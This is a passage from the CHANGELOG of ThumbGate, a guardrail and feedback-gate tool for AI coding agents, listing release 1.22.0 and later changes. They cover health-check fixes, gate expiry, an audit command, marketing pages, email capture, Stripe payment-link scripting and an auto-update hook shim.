  distinguish the two classes. Response shape is backwards-compatible
  (adds `degraded` and `severity` fields; existing consumers ignore them).

  Regression test pins the new behavior: a missing build-metadata file
  must return 200 (not 503) and must set status='degraded'.

- [#2280](https://github.com/IgorGanapolsky/ThumbGate/pull/2280) [`7b65511`](https://github.com/IgorGanapolsky/ThumbGate/commit/7b65511973ea2474d1cb0a93edb4bc5e484671c7) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(landing): replace broken 90-second demo link with honest CTA

  The hero "Watch the 90-second demo" anchor on `/` pointed to `#demo`,
  which scrolled to a section that no longer hosts a video — the link
  landed visitors on an empty placeholder. Replace with an honest CTA
  that directs to a real, available surface so the landing-page promise
  matches what's actually there. Companion E2E coverage updated in
  `tests/e2e/index-page-clickability.spec.js`.

- [#2293](https://github.com/IgorGanapolsky/ThumbGate/pull/2293) [`5c4e0eb`](https://github.com/IgorGanapolsky/ThumbGate/commit/5c4e0eb1a507fb1163182bfe00a07f97a90dc830) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Ship the self-healing health-check runtime in the npm package so `thumbgate self-heal` works from published installs.

- [#2293](https://github.com/IgorGanapolsky/ThumbGate/pull/2293) [`5c4e0eb`](https://github.com/IgorGanapolsky/ThumbGate/commit/5c4e0eb1a507fb1163182bfe00a07f97a90dc830) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Ship `scripts/silent-failure-cluster.js` in the npm package so the experimental `THUMBGATE_SILENT_FAILURE_CLUSTERING=1` meta-agent lane works from published installs, not only source checkouts.

- [#2285](https://github.com/IgorGanapolsky/ThumbGate/pull/2285) [`baef4ec`](https://github.com/IgorGanapolsky/ThumbGate/commit/baef4ec5947041561ca29bc40615f5059064abe4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(ul): silent-failure clustering as a candidate source for meta-agent-loop (experimental, off by default)

  New module `scripts/silent-failure-cluster.js` mines failed tool calls (exit_code != 0 or matching the existing `ERROR_PATTERNS`) from the JSONL conversation logs, excludes any failure within ±5 min of a feedback-log entry (already in the HITL loop), normalizes paths and redacts secrets in args, then clusters by `(tool, normalized-arg-signature)` with a min cluster size of 3. Each cluster is emitted as a candidate prevention rule tagged `origin: 'silent-failure-cluster'` and flows through the EXISTING `meta-agent-loop.js` hit-rate / fp-rate scoring — no guardrail is bypassed.

  **Experimental — off by default.** Enable with `THUMBGATE_SILENT_FAILURE_CLUSTERING=1`. Pre-existing behavior is unchanged when the flag is unset. Only useful on workspaces generating ≥ 50 tool calls/day; below that threshold the module skips cleanly with `skippedReason: 'insufficient-data'`. No new npm dependencies.

## 1.22.0

### Minor Changes

- [#2146](https://github.com/IgorGanapolsky/ThumbGate/pull/2146) [`8fd9a3f`](https://github.com/IgorGanapolsky/ThumbGate/commit/8fd9a3f80a4e01b6562dfc741cfb2e8265ab4faf) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Adds the `adapters/xai-grok/` directory documenting that ThumbGate works on xAI's **Grok Build CLI** (launched May 14, 2026) with **zero new configuration**. Grok Build deliberately adopted Claude Code's conventions — it auto-detects AGENTS.md / CLAUDE.md, MCP servers, hooks, and Anthropic Skills format on launch. The existing `adapters/claude/.mcp.json` works unchanged.

  The new `adapters/xai-grok/README.md` documents:
  - What Grok Build is + which conventions it adopted
  - How to wire ThumbGate (use the existing Claude config; nothing new needed)
  - What ThumbGate surfaces Grok Build picks up (MCP server, PreToolUse hook, CLAUDE.md rules, Skills, gate-check feedback)
  - Verification steps via Grok Build's `/mcps` / `/hooks` / `/skills` modals
  - **Explicit "not yet end-to-end verified"** caveat — SuperGrok Heavy access is gated behind their tier. Honest framing pending operator verification with screenshots from the inspect modal.

  Also: `adapters/README.md` gains the xai-grok line in the adapter matrix.

  Holding the landing-page agent-compatibility list update until an operator confirms end-to-end with screenshots. Per CLAUDE.md Honesty Protocol, "works on Grok Build" as a marketing claim needs proof, not just upstream-convention compatibility.

- [#2187](https://github.com/IgorGanapolsky/ThumbGate/pull/2187) [`92f8e4b`](https://github.com/IgorGanapolsky/ThumbGate/commit/92f8e4b171ab75847f24e78efa139da7a71db95c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Claim the "Agent Manager" role as our ICP, after Anthropic publicly named it (per @dani_avila7's thread). Three changes:
  1. **`public/agent-manager.html` — new ICP landing page.** Direct address to the role Anthropic named — hybrid PM/engineer DRI who owns CLAUDE.md hierarchy, the plugin marketplace, permissions policy, and which skills ship. Includes a five-row mapping table from "what the Agent Manager owns" to "what ThumbGate ships for each," the three-phase rollout pattern with where we fit, and CTAs into the existing Workflow Hardening Sprint intake and Pro checkout.

  2. **`src/api/server.js`** — dedicated `/agent-manager` (and `/agent-manager.html`) route. Routed through `servePublicMarketingPage` so thread arrivals from X/Bluesky/LinkedIn capture UTM attribution and `landing_page_view` telemetry with `pageType: 'agent_manager'`.

  3. **`public/index.html`** — small addition to the existing ICP link row (Compare / Platform / Regulated): "Built for the Agent Manager →". Zero layout risk, claims the SEO term while search volume is being created.

  Reply draft to @dani_avila7 was appended to `.thumbgate/reply-drafts.jsonl` (gitignored, draft-only per CLAUDE.md social policy). CEO review required before posting.

- [#2235](https://github.com/IgorGanapolsky/ThumbGate/pull/2235) [`33e45aa`](https://github.com/IgorGanapolsky/ThumbGate/commit/33e45aaf23ef16e5471045f686d87333a68db8c3) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add the `thumbgate audit` command — the AI Bill Auditor.

  `thumbgate audit <transcript>` scans an agent session transcript for repeat-mistake patterns (force-push retry loops, hallucinated-import retries, apology/reasoning-reset cycles) and reports the estimated token waste each pattern costs. It is the diagnostic wedge for the "Repeat Tax" — the recurring spend ThumbGate's gates exist to eliminate.

  Ships `scripts/audit.js` (the heuristic engine, `runAudit()`), wires the `audit` command into the CLI switch and the `cli-schema.js` command registry, and bumps the public-bundle ratchet baseline 258 → 259 for the one new bundled file.

- [#2139](https://github.com/IgorGanapolsky/ThumbGate/pull/2139) [`bf964cf`](https://github.com/IgorGanapolsky/ThumbGate/commit/bf964cff93573b28865e15ee2763eda002447bdb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Adds the `/broker-audit` public landing page route serving `src/api/static/broker-audit.html` — the wedge surface for the real-estate broker cold-outreach campaign.

  The route serves a free-audit-primary, $49-fast-lane-secondary funnel that matches the offer in the in-flight 65-broker cold email batch. Trust signals (refund language, no-call-required, response-time SLA) ride above the fold; the $49 Stripe link routes to a verified payment_link on the Saas Growth Dispatch account with `after_completion` → `/success`.

  Cleanly scoped: only `src/api/server.js` (+19 lines for the route handler) and the new static file. No other routes touched. Plays alongside existing `/checkout/pro` and `/pricing` paths without modification.

- [#2125](https://github.com/IgorGanapolsky/ThumbGate/pull/2125) [`2bffd3a`](https://github.com/IgorGanapolsky/ThumbGate/commit/2bffd3a6b92f40f97cfec905c96fc2d398191b28) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bumps `protobufjs` from 7.5.6 to 8.3.0. This is a major version bump upstream (7.x to 8.x) and may include breaking changes to the protobufjs API surface. ThumbGate's usage should be re-verified against the v8 changelog. Lockfile-only change at the dependency level; downstream consumers should treat this as a notable upgrade.

- [#2067](https://github.com/IgorGanapolsky/ThumbGate/pull/2067) [`c0faeea`](https://github.com/IgorGanapolsky/ThumbGate/commit/c0faeeaa5c76a06ec0d9a2f73e5cc27e87c9c27d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `/case-studies` public surface — first proof page for thumbgate.ai. Until now visitors landed on CLI install commands with zero evidence that anyone actually got value from the product. First entry is the Aiventyx Teams integration: real third-party CTR signal (62%, 5 clicks on 8 views), concrete fix description (added `teams` to `TRACKED_LINK_TARGETS`), and verification quote from the partner's own incognito test. Live `/go/teams?utm_source=case-study` link lets buyers reproduce the redirect themselves. Cross-links to /pricing/, /privacy/, /terms/, /support/ make this a buyer-trust hub.

- [#2077](https://github.com/IgorGanapolsky/ThumbGate/pull/2077) [`22b5e71`](https://github.com/IgorGanapolsky/ThumbGate/commit/22b5e71b10069203a31fc158b684c836002bb555) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `/compare/heidi` deep-dive page positioning ThumbGate as the behavior-enforcement layer (PreToolUse hook + lesson DB) next to Meterian's HEIDI as the supply-chain layer (manifest scanning + MCP-served vuln data). Honest framing: not a competitor, complementary stack. Adds a third comparison card on `/compare` linking to the page. Both tools are free at base, both local-first, run on the same machine without conflict. Pre-empts the buyer confusion that will land when "AI coding security" googlers see both products on the same search-result page.

- [#2083](https://github.com/IgorGanapolsky/ThumbGate/pull/2083) [`bc32720`](https://github.com/IgorGanapolsky/ThumbGate/commit/bc32720f8e9a01ccbaabef62e834da4b4293f451) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/eval_gate_classifier.py` — the first end-to-end ML pipeline in the repo. Loads `.thumbgate/feedback-log.jsonl`, builds features (TF-IDF on context + bag-of-tags + bag-of-categories), stratified train/test split, fits `LogisticRegression(class_weight='balanced')`, scores precision/recall/F1 (per-class + macro), ROC-AUC, PR-AUC, and full `classification_report`, then serializes the fitted pipeline with `joblib.dump` and writes a metrics card to `<feedback-dir>/eval/`. Run via `npm run eval:classifier`. sklearn / joblib / scipy are intentionally NOT runtime deps of the npm package — install via `pip install scikit-learn joblib` to enable. Pinned by `tests/eval-gate-classifier.test.js` (skips gracefully if sklearn isn't installed in CI).

- [#2142](https://github.com/IgorGanapolsky/ThumbGate/pull/2142) [`439b57f`](https://github.com/IgorGanapolsky/ThumbGate/commit/439b57f1d03d6e83250e96d7732403f486954c22) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - **Fix: `hook-auto-capture` crashed with `MODULE_NOT_FOUND` in published thumbgate@1.19.0.**

  `scripts/cli-feedback.js` did an unconditional `require('./history-distiller')`. But `history-distiller.js` is a `PRIVATE_CORE_MODULE` — present in the source checkout and in `ThumbGate-Core`, but intentionally excluded from the public npm tarball (see `tests/public-package-boundary.test.js`). When a published install ran the Claude Code `UserPromptSubmit` hook (`hook-auto-capture`), the `require` chain reached `cli-feedback.js`, hit the missing `history-distiller`, and threw — meaning every `thumbs up:` / `thumbs down:` typed in a hooked agent was silently dropped.

  Fix: switched the require to `loadOptionalModule('./history-distiller', () => ({ distillFromHistory: () => null }))`, matching the pattern already in use by `scripts/feedback-loop.js` and `src/api/server.js`. The caller in `processInlineFeedback` already handles `distillResult === null` gracefully, so the public-shell state degrades cleanly: feedback is still captured, distillation is skipped.

  Regression test in `tests/public-package-boundary.test.js#cli-feedback loads and runs in public-tarball state` forces the public-shell state via the existing `withBoundaryFallbackModule` helper and asserts `processInlineFeedback` returns a feedback record with `distillResult` either null or an object. This locks the bug class for cli-feedback.

- [#2140](https://github.com/IgorGanapolsky/ThumbGate/pull/2140) [`b641443`](https://github.com/IgorGanapolsky/ThumbGate/commit/b6414432c0e47638c9a80f1696000a0d5050a364) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add goal contracts to the evidence-before-done MCP gate so multi-agent worker/reviewer/orchestrator loops can require explicit proof actions before completion claims pass.

- [#2269](https://github.com/IgorGanapolsky/ThumbGate/pull/2269) [`41e6e59`](https://github.com/IgorGanapolsky/ThumbGate/commit/41e6e599eb20314f9ab0a8e637fae7c45197ae78) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(mcp): add `suggest_fix` tool for corrective action lookup from lesson DB
  feat(context-packs): auto-assemble context packs from top failure patterns
  feat(stats): first-time fix rate tracking with per-gate recurrence
  feat(stats): gate calibration analysis (over-blocking/well-calibrated/insufficient data)

- [#2252](https://github.com/IgorGanapolsky/ThumbGate/pull/2252) [`2a88b24`](https://github.com/IgorGanapolsky/ThumbGate/commit/2a88b2450c31fce70a33938eb6c2eedb9a530feb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `thumbgate notes` — a per-repo running implementation-notes capture for AI coding agents, inspired by the prompt pattern Anthropic's Thariq (@trq212) shared on X for Claude Code workflows.

  The pattern: as an agent implements against a spec, ambiguities and tradeoffs come up. Capturing them as they happen — instead of relying on the agent's session memory — keeps the human in the loop without slowing the agent down. ThumbGate now persists those decisions to `.thumbgate/implementation-notes.{md,jsonl}` (gitignored) and can promote any entry to a durable lesson via the existing capture-feedback pipeline.

  New surface:
  - `thumbgate notes append --decision="..." [--tool=<name>] [--rationale="..."] [--signal=info|up|down] [--tags=a,b,c]`
  - `thumbgate notes list [--limit=N] [--json]`
  - `thumbgate notes show <id>`
  - `thumbgate notes promote <id>` — calls the feedback-capture module to convert a note into a lesson.

  Module: `scripts/implementation-notes.js` (dependency-injection on `capture` to stay free of hard imports from the feedback pipeline). 8 tests in `tests/implementation-notes.test.js`.

  Hook integration (PostToolUse auto-append) is left for a follow-up so this PR can land standalone — the CLI surface is independently useful and exercised by tests.

- [#2198](https://github.com/IgorGanapolsky/ThumbGate/pull/2198) [`518c5cf`](https://github.com/IgorGanapolsky/ThumbGate/commit/518c5cf69404e4dae225df5bf8a36dc476b94bcc) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add npm install-email capture wedge to convert ~5,000 monthly installers into a re-engageable list.

  **The problem.** Daily revenue audit, May 19: 5,071 npm installs in last 30 days, ~3,925 visitors to thumbgate.ai/30d, 257 Stripe checkout starts, **0 external paid conversions**. The postinstall banner is the only surface every installer touches and it had no email capture. Zero leads collected from the entire 30-day install volume.

  **Fix:**
  1. **`bin/cli.js subscribe` subcommand.** `npx thumbgate subscribe you@company.com` POSTs `{ email, source, installId, cliVersion }` to `/v1/marketing/install-email`. Validates email shape client-side; never prompts interactively (postinstall must stay CI-safe). Per-attempt timeout 8s, exit codes 0/1/2/3 for success / bad-input / server-rejection / network-error.

  2. **`POST /v1/marketing/install-email` server route in `src/api/server.js`.** Validates email against RFC 5321-bounded regex, clips overlong source/installId/cliVersion fields, persists capture to a **dedicated `marketing-install-emails.jsonl` ledger** (the standard telemetry sanitizer strips PII by design, so a separate sink is required), emits a privacy-clean `marketing_install_email_captured` telemetry ping for funnel attribution, then fires `sendNewsletterWelcomeEmail` via the existing Resend mailer. Mailer failure (e.g., `RESEND_API_KEY` unset) does NOT fail the capture — the operator can drip later from the ledger.

  3. **`bin/postinstall.js` banner update.** New line `npx thumbgate subscribe you@company.com` between the free-start lines and the dashboard URL, sized to fit the existing box.

  4. **`tests/install-email-capture.test.js` — 8 tests, all green:**
     - OPTIONS preflight returns CORS headers
     - POST happy path: ok:true, ledger row written, telemetry ping fired WITHOUT email field
     - POST missing email → 400 invalid_email
     - POST malformed email → 400 invalid_email
     - POST invalid JSON → 400 invalid_json
     - POST oversized body → 413 payload_too_large
     - POST oversized non-email fields → clipped to defaults (source) or null (installId/cliVersion), not crash
     - postinstall.js source contains the `npx thumbgate subscribe` line

  **What this PR does NOT do:**
  - Does not change the postinstall banner outside the single new line.
  - Does not add a Stripe-side flow.
  - Does not assume `RESEND_API_KEY` is set; capture works without it.
  - Does not collect any PII in the standard telemetry stream — the dedicated ledger is the only place email lands.

  **Expected outcome at 5% opt-in:** ~250 captured emails / 30 days vs current 0. Even at 1% it is 50/month — meaningfully better than zero.

- [#2119](https://github.com/IgorGanapolsky/ThumbGate/pull/2119) [`4deb042`](https://github.com/IgorGanapolsky/ThumbGate/commit/4deb042216e850dec733ad6b4867a38690bbd490) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - **Moat decision (2026-05-18, audit-based).** Settles the "is the public/private split real?" question. Audit found 212 of 216 Core scripts also ship publicly via npm (98% overlap). The previous CLAUDE.md framing was aspirational; in practice the boundary did not exist.

  This commit picks Option A from the strict assessment: **hosted-services moat, not closed-source intelligence.** Public code is permissive on purpose. The defensibility surfaces are (a) hosted infrastructure + reliability, (b) adapter compatibility matrix across Claude / Cursor / Codex / Gemini / Amp / Cline / OpenCode, (c) the dashboard + DPO export pipeline, (d) sprint / setup support revenue.

  Surfaces:
  - `MOAT.md` — full reasoning, including the 412 / 216 / 212 / 4 file-count breakdown
  - `CLAUDE.md` — "Product Architecture Split" section rewritten as "Moat — Hosted Services, Not Closed-Source Intelligence." Four active rules replace the previous five aspirational ones
  - `tests/public-bundle-ratchet.test.js` — pins the npm bundle file count at the 2026-05-18 baseline (254 files). Can decrease, cannot increase without a baseline bump + CHANGELOG note. Override env var `THUMBGATE_BUNDLE_RATCHET_BASELINE` documented inline
  - `package.json` — `test:public-bundle-ratchet` wired into the main `test` chain so the regression-guard runs

  `tests/public-core-boundary.test.js` is unchanged and stays green — it tests that default public CI doesn't depend on Core, which is still a real correctness property.

- [#2191](https://github.com/IgorGanapolsky/ThumbGate/pull/2191) [`7ae4a15`](https://github.com/IgorGanapolsky/ThumbGate/commit/7ae4a158bc42d02c136af23ef2071682bed0cdd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Automate post-deploy verification of top-level marketing pages.

  The existing `.github/workflows/deploy-verify.yml` already checks `/health` version and `/dashboard` after every push to main, plus sample-curls any `public/learn|guides|compare/*.html` route added in the diff. Top-level marketing pages — `/`, `/pro`, `/federal`, `/numbers`, `/llm-context.md`, `/robots.txt`, `/sitemap.xml` — had no automated coverage; a deploy that 500'd or returned blank HTML on those routes would only be caught by a real visitor.

  This PR closes that gap with three additive surfaces:
  1. **`config/post-deploy-marketing-pages.json`** — sentinel manifest. Each entry pairs a route with a stable body-copy sentinel string. Adding a new top-level marketing page = appending to JSON, no workflow edit required.

  2. **`scripts/verify-marketing-pages-deployed.js`** — config-driven probe. Curls each manifest entry against `https://thumbgate-production.up.railway.app` (overridable via `THUMBGATE_PROD_URL` env or `--prod-url=…`), asserts sentinel present in response body. Exit 0 on full pass, 1 on any miss. Human or `--json` output. Browser-shaped UA so bot-deflection interstitials don't trigger false positives.

  3. **`.github/workflows/deploy-verify.yml`** — new step `Verify top-level marketing pages still match sentinels` after the existing `/dashboard` check. The success and failure PR comments now surface "**N/M** top-level marketing pages match their sentinel manifest" or the failure detail.

  Verified locally: probe runs against current production returns **8/8 pages PASS**. 16 unit tests at **87.69% line coverage**, **89.58% branch coverage** on the probe script — comfortably above SonarCloud's 80% gate.

  Ratchet ceilings bumped 254 → 256 (both `tests/public-bundle-ratchet.test.js` and `tests/package-boundary.test.js`) for the probe script + manifest JSON. The probe ships in the public npm bundle so external operators self-hosting ThumbGate get the same regression guard against their own deployment.

- [#2193](https://github.com/IgorGanapolsky/ThumbGate/pull/2193) [`b1f0160`](https://github.com/IgorGanapolsky/ThumbGate/commit/b1f01602e0ab0c5c59fe0f3ab52cbf9f51562ca2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(security): implement high-ROI PostgreSQL AI guardrails (Google AI DB mandate)

- [#2068](https://github.com/IgorGanapolsky/ThumbGate/pull/2068) [`14ca38a`](https://github.com/IgorGanapolsky/ThumbGate/commit/14ca38ab90fa4640bc891115fdcbf8f4f06a66c8) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Reverse trial, README hero rewrite, and GTM content for first-dollar push.
  - **Reverse trial**: 14-day full Pro access for new installs. `isInTrialPeriod()` checks install-ID file age; `isProTier()` grants Pro during trial window. Post-install banner announces trial with dashboard URL and upgrade path.
  - **README hero**: Replaced wordy 15-line opening with tight pain-first copy and a concrete blocked-action terminal example. Leads with "AI agents repeat mistakes. You pay for every retry."
  - **GTM content**: Show HN post, Reddit r/ClaudeAI post, Twitter build-in-public thread, 30-second demo script, README hero draft — all in `docs/marketing/`.
  - **Test coverage**: Updated rate-limiter tests for trial functions and postinstall tests for new banner content. All passing.

- [#2178](https://github.com/IgorGanapolsky/ThumbGate/pull/2178) [`64ee4b3`](https://github.com/IgorGanapolsky/ThumbGate/commit/64ee4b320d7e0961527f918abb8d7051b3fc2742) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix the revenue funnel narrative — three changes that stop the page from arguing against its own paid tier.

  **Pro checkout interstitial (`/checkout/pro`)** — drop "MIT-licensed CLI included" and "MIT open source · no vendor lock-in" from the trust bar; they advertise the reason not to pay. Lead instead with what the subscription actually buys: hosted lesson sync across machines, adapter matrix for 7 agent runtimes, hosted dashboard, 24×7 ops.

  **Pro card on `/` home page** — same fix at the top of the price column. The free npm package is local-only and never expires; Pro is the operated hosted state. Make that the first thing the visitor reads.

  **npm postinstall banner** — add the hosted dashboard URL so installers know it exists, and replace "personal local dashboard, DPO export" with the hosted-state Pro value-prop. At ~5,000 installs/30d this is the highest-leverage surface we have for converting installs into site visits.

  **Removed bare "$4,800/mo + $7,500 sprint" enterprise pricing** from the Regulated tier on the home page — keep it for the intake call instead of scaring retail buyers.

  Motivation: external customer audit shows lifetime external revenue = $0 and 2,252 checkout sessions with 1 external completion (0.04%). MOAT.md openly states 212 of 216 Core scripts ship publicly. Until the page answers "why pay when npm install gives me everything," the funnel will keep producing this result.

- [#2110](https://github.com/IgorGanapolsky/ThumbGate/pull/2110) [`eca1d4e`](https://github.com/IgorGanapolsky/ThumbGate/commit/eca1d4eca0a0c9541aa5ce0019676f050716c3db) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Auto-promoted gates now expire. Default TTL is 90 days from promotion; tunable via `THUMBGATE_RULE_TTL_DAYS`. Gates that fire within the window have their TTL refreshed automatically (high-signal rules survive, dormant ones age out). Manually force-promoted gates (`MANUAL=1`) remain permanent (`expiresAt=null`).

  Addresses the public critique from r/ClaudeCode (MomSausageandPeppers, 2026-05-17): "make single thumbs-down promotion reversible or expiry-bound; otherwise accidental dislikes become policy forever." Previously, one thumbs-down at `BLOCK_THRESHOLD` could pin a gate on disk indefinitely with no decay path.

  New exports on `scripts/auto-promote-gates.js`:
  - `expireGates(data, now?)` — sweeps expired gates, refreshes recently-fired ones
  - `recordGateFire(data, gateId, now?)` — call when a gate actually blocks; updates `lastFiredAt` and extends `expiresAt`
  - `getRuleTtlDays()` / `getRuleTtlMs()` / `DEFAULT_RULE_TTL_DAYS`

  `promote()` now calls `expireGates()` before the promotion loop, so every daily run garbage-collects stale rules. New gate records carry `expiresAt` (ISO date) and `lastFiredAt` (null until first block). Malformed input (missing `gates`, non-array `gates`) is tolerated without throwing.

  10 new unit tests in `tests/auto-promote-gates.test.js` cover TTL defaults, env override (with negative/non-numeric fallback), expiry sweep, refresh-on-fire, permanent-gate semantics, and malformed-input tolerance. All 30 tests in the file pass.

- [#2149](https://github.com/IgorGanapolsky/ThumbGate/pull/2149) [`9f41191`](https://github.com/IgorGanapolsky/ThumbGate/commit/9f41191fc05b39a2617c7ac994ad322780cc6f2f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Adds `scripts/stripe-payment-link-update.js` — the API-reachable lever for branded checkout pages. Stripe's `business_profile` + `branding` endpoints reject own-account writes (verified HTTP 403 on 2026-05-18), but `stripe.paymentLinks.update(id, params)` works on own-account links.

  Targets the 3 customer-facing Payment Links documented in `docs/audits/payment-links-2026-05-18.md`:
  - **$499 Sprint Diagnostic** (`buy.stripe.com/3cI7sLgH25v8dWh5e33sI0o`)
  - **$1,500 Workflow Hardening Sprint** (`buy.stripe.com/8x25kDcqMaPs9G15e33sI0p`)
  - **$97 OpenClaw Governance Kit** (`buy.stripe.com/bJe14naiE9Lo7xT49Z3sI12`)

  For each, sets:
  1. `custom_text.submit.message` — refund window + delivery promise (the urgency/trust copy buyers see on the checkout page)
  2. `metadata` — `utm_source`, `cta_id`, `attribution_version`, `offer_kind` (so paid conversions can be attributed back to the campaign)
  3. `automatic_tax.enabled = true` (so international buyers see correct totals)

  10 unit tests against a mocked Stripe SDK cover: empty-link planning, full-link no-op, dry-run-no-writes, missing-slug error, page-traversal in `resolvePlinkId`, applyAll across all targets, and human-readable rendering. All passing.

  Workflow `stripe-payment-link-update.yml` runs `--dry-run` on every push to the branch (so every commit shows what would change before merge) and only writes on explicit `workflow_dispatch` with `mode=apply`. Concurrency-gated so two runs can't race.

  The other 97 active Payment Links on the account are deliberately left alone — they're noise from past iterations and changing them risks breaking embeds we don't know about.

- [#2244](https://github.com/IgorGanapolsky/ThumbGate/pull/2244) [`51f545c`](https://github.com/IgorGanapolsky/ThumbGate/commit/51f545cc4a3e255cd0c2a4efa36c722b198d4e3f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Adds Volta-style auto-update shim at `~/.thumbgate/bin/thumbgate-hook`. Hook commands now resolve through a stable shim that always runs `thumbgate@latest`, surviving across version bumps without re-wiring Claude settings. Fast path uses cached runtime binary; slow path falls back to `npx --yes thumbgate@latest`.

### Patch Changes

- [#2167](https://github.com/IgorGanapolsky/ThumbGate/pull/2167) [`22de2e0`](https://github.com/IgorGanapolsky/ThumbGate/commit/22de2e03b0590d9cae6e33733df705cd1b41ab45) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Aligns `.claude-plugin/plugin.json` and `.claude-plugin/marketplace.json` with the Anthropic official plugin marketplace submission form (https://claude.ai/settings/plugins/submit). Changes:

  **plugin.json:**
  - Short description rewritten to the submission-form copy (178 chars, under the 200-char form limit, includes "PreToolUse Pre-Action Checks" for backward compat with the claude-mcpb regression test)
  - Author block now includes email + url
  - Added `category: "developer-tools"`
  - Keywords expanded to include the 8 submission-form tags (guardrails, pretooluse, hooks, feedback, rlhf, dpo, agent-safety, workflow-hardening)

  **marketplace.json:**
  - Same short description
  - New `longDescription` field — the full tripwire-not-memory-layer narrative from the submission form (verifiable claims only: 33 pre-action checks, Claude Code / Cursor / Codex / Gemini / Amp / Cline / OpenCode adapter coverage, NIST/SOC2/OWASP/CWE tags, DPO export, Free + Pro $19/mo tiers)
  - `category: "developer-tools"` + 8 submission-form `tags`
  - New `capabilities` block: skills 2, commands 5, agents 1, hooks 3, mcpServer "thumbgate serve"
  - New `installCommand: "/plugin install thumbgate@claude-plugins-official"`
  - Author email + url
  - `keywords` expanded to match

  51/51 tests pass across `version-metadata`, `package-boundary`, `claude-mcpb`, `skill-exporter`, `thumbgate-skill`, `public-package-parity`. Bundle ratchet unchanged.

  This is the minimum manifest delta the marketplace submission needs. Demo GIF + npm version bump are separate workstreams.

- [#2091](https://github.com/IgorGanapolsky/ThumbGate/pull/2091) [`a3ef495`](https://github.com/IgorGanapolsky/ThumbGate/commit/a3ef495a06ebb8ace931c7bd404cd7c30d33f81d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/conversion-rate-stats.js` — honest Bayesian beta-binomial conversion-rate estimation for low-N revenue data.

  The audit on 2026-05-15 surfaced the right ML investment given ThumbGate's data volume: with only 3 lifetime orders and ~200 visitors per surface, frequentist conversion = charges/visitors produces dishonest rankings ("/pricing converts at 100%!" from one lucky charge on 1 visitor). The fix is a Bayesian beta-binomial model with a weakly-informative prior (Beta(1, 19), reflecting "most dev-tool surfaces convert at ~5% with broad uncertainty"). The posterior gives a credible interval that gets narrower as N grows: wide and honest at N=0, tight around the empirical rate at N=10k. Same code path, no need to switch models when data finally arrives.

  The module exports:
  - `posteriorParameters({successes, trials, priorAlpha, priorBeta})` — pure stats
  - `estimateConversionRate(...)` — returns posterior mean, mode, 95% credible interval, and a verdict (`insufficient_data` / `wide_uncertainty` / `credible`)
  - `rankSurfaces(surfaces, opts)` — ranks by lower-bound of credible interval (pessimistic ranking) by default. Prevents allocating traffic to a surface whose point estimate is high but whose lower bound is near zero.
  - `renderConversionMarkdown(ranked)` — produces a markdown table ready to drop into the unified revenue rollup once [#2090](https://github.com/IgorGanapolsky/ThumbGate/issues/2090) lands.

  Implementation includes a Lanczos approximation of log Γ, a Lentz continued-fraction evaluator for the regularized incomplete beta (CDF), and bisection on the CDF for the quantile function. No external dependencies — all pure-JS math.

  20 unit tests cover: known logΓ values, CDF identity at Beta(1,1) = uniform, Beta(2,2) symmetry, quantile/CDF round-trip, prior + observation accumulation, N=0 returns the pure prior, N=10k tightens to the empirical rate, the "N=2 trap" (1 conversion of 2 visitors maps to ~9% posterior, NOT 50%), verdict cutoffs, pessimistic-ranking ordering, and markdown render.

  Standalone for now; will fold into the unified revenue rollup as a follow-up after [#2090](https://github.com/IgorGanapolsky/ThumbGate/issues/2090) lands so we don't fight merge conflicts on the same file. Also reusable by `scripts/thompson-sampling.js` for adaptive surface allocation when transaction volume justifies it.

- [#2257](https://github.com/IgorGanapolsky/ThumbGate/pull/2257) [`911aee7`](https://github.com/IgorGanapolsky/ThumbGate/commit/911aee76d0c5747ab58a096d5a57670abd56303c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix `/health` reporting the wrong `buildSha` when a stale `THUMBGATE_BUILD_SHA` env var lingers on the runtime host. Invert precedence in `scripts/build-metadata.js`: the immutable JSON file baked into the Docker image at build time (which always matches the deployed code) now wins over mutable runtime env vars. Env vars fill in only when the file has no SHA.

  Also tightens the env-branch condition: previously a stray `THUMBGATE_BUILD_GENERATED_AT` with no SHA would short-circuit to `{ buildSha: null }`, losing both signals. Now the env branch requires an explicit SHA before being trusted.

  Background: 2026-05-20 — prod `/health` reported `version=1.21.2` but `buildSha=92f8e4b1` (a commit from days earlier). Root cause: the `Set Railway environment variables` step is gated by `RAILWAY_SYNC_VARIABLES=false` by default, so a once-set `THUMBGATE_BUILD_SHA` on Railway was never refreshed by subsequent deploys. The freshly-stamped `config/build-metadata.json` baked into the image had the correct SHA, but the env-wins precedence caused `resolveBuildMetadata` to return the stale env value instead.

  Side benefit: the `Verify deployment health` step in `.github/workflows/deploy-railway.yml` compares `LIVE_SHA` to `$GITHUB_SHA`; with this fix, that comparison now succeeds against the freshly-baked file SHA, unblocking the gate.

